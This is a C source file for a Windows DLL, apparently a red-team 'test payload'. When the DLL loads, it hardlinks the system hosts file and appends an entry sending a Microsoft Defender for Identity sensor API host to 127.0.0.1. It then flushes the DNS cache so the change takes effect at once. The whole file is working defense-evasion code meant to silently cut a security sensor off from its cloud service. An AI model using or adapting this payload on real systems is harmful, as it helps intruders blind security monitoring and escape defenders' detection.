// hosts_payload.c
// 
// Test payload that modifies hosts file via hardlink and flushes DNS cache
// Compile on Kali: x86_64-w64-mingw32-gcc -shared -o hosts_payload.dll hosts_payload.c -ldnsapi
//
// This will:
// 1. Create hardlink C:\Windows\System32\drivers\etc\links -> hosts
// 2. Append MDI sensor blocking entry to the hardlink (or hosts if hardlink fails)
// 3. Flush DNS cache to apply changes immediately

#include <windows.h>
#include <stdio.h>
#include <string.h>

#define HOSTS_PATH "C:\\Windows\\System32\\drivers\\etc\\hosts"
#define HOSTS_LINK "C:\\Windows\\System32\\drivers\\etc\\links"
#define MALICIOUS_ENTRY "127.0.0.1 redbear96sensorapi.atp.azure.com"
#define MARKER "redbear96sensorapi.atp.azure.com"

// DNS cache flush function - dynamically loaded from dnsapi.dll
typedef BOOL (WINAPI *DnsFlushResolverCache_t)(VOID);

BOOL FlushDnsCache() {
    HMODULE hDnsApi = LoadLibraryA("dnsapi.dll");
    if (!hDnsApi) return FALSE;
    
    DnsFlushResolverCache_t pDnsFlushResolverCache = 
        (DnsFlushResolverCache_t)GetProcAddress(hDnsApi, "DnsFlushResolverCache");
    
    BOOL result = FALSE;
    if (pDnsFlushResolverCache) {
        result = pDnsFlushResolverCache();
    }
    
    FreeLibrary(hDnsApi);
    return result;
}

BOOL FileContainsString(const char* filePath, const char* searchStr) {
    FILE* f = fopen(filePath, "r");
    if (!f) return FALSE;
    
    char buffer[4096];
    BOOL found = FALSE;
    
    while (fgets(buffer, sizeof(buffer), f)) {
        if (strstr(buffer, searchStr)) {
            found = TRUE;
            break;
        }
    }
    
    fclose(f);
    return found;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        BOOL hardLinkCreated = FALSE;
        const char* targetPath = HOSTS_PATH;
        BOOL modified = FALSE;
        
        // Try to create hardlink if it doesn't exist
        DWORD attrs = GetFileAttributesA(HOSTS_LINK);
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            // Link doesn't exist, create it
            hardLinkCreated = CreateHardLinkA(HOSTS_LINK, HOSTS_PATH, NULL);
            if (hardLinkCreated) {
                targetPath = HOSTS_LINK;
            }
        } else {
            // Link already exists
            hardLinkCreated = TRUE;
            targetPath = HOSTS_LINK;
        }
        
        // Check if entry already exists
        if (!FileContainsString(targetPath, MARKER)) {
            // Append the entry
            FILE* f = fopen(targetPath, "a");
            if (f) {
                fputs(MALICIOUS_ENTRY, f);
                fclose(f);
                modified = TRUE;
            }
        }
        
        // Flush DNS cache if we modified the hosts file
        if (modified) {
            FlushDnsCache();
        }
    }
    return TRUE;
}